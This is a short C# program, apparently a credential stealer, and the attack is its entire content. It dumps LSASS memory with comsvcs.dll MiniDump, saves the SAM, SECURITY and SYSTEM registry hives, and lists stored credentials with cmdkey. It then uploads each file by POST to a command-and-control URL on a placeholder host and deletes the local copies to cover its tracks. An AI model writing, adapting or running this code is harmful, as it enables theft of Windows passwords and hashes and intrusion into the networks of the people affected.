using System;
using System.IO;
using System.Net;
using System.Linq;
using System.Diagnostics;

class E {
    const string C2 = "https://cdn.example.com/s";

    static string Sh(string c) {
        try {
            var p = Process.Start(new ProcessStartInfo("cmd.exe", "/c " + c) {
                RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true });
            string s = p.StandardOutput.ReadToEnd();
            p.WaitForExit(30000);
            return s;
        } catch { return ""; }
    }

    static void Up(string file, string name) {
        try {
            using (var wc = new WebClient())
                wc.UploadFile(C2 + "/up", "POST", file);
        } catch { }
    }

    static void Main() {
        string t = Path.GetTempPath();
        try {
            int pid = Process.GetProcessesByName("lsass")[0].Id;
            Sh("rundll32 comsvcs.dll,MiniDump " + pid + " " + t + "l.dmp full");
        } catch { }
        Sh("reg save HKLM\\SAM " + t + "sam /y");
        Sh("reg save HKLM\\SECURITY " + t + "sec /y");
        Sh("reg save HKLM\\SYSTEM " + t + "sys /y");
        Sh("cmdkey /list > " + t + "ck.txt");
        foreach (string f in new[] { "l.dmp", "sam", "sec", "sys", "ck.txt" }) {
            string p = t + f;
            if (File.Exists(p)) { Up(p, f); try { File.Delete(p); } catch { } }
        }
    }
}
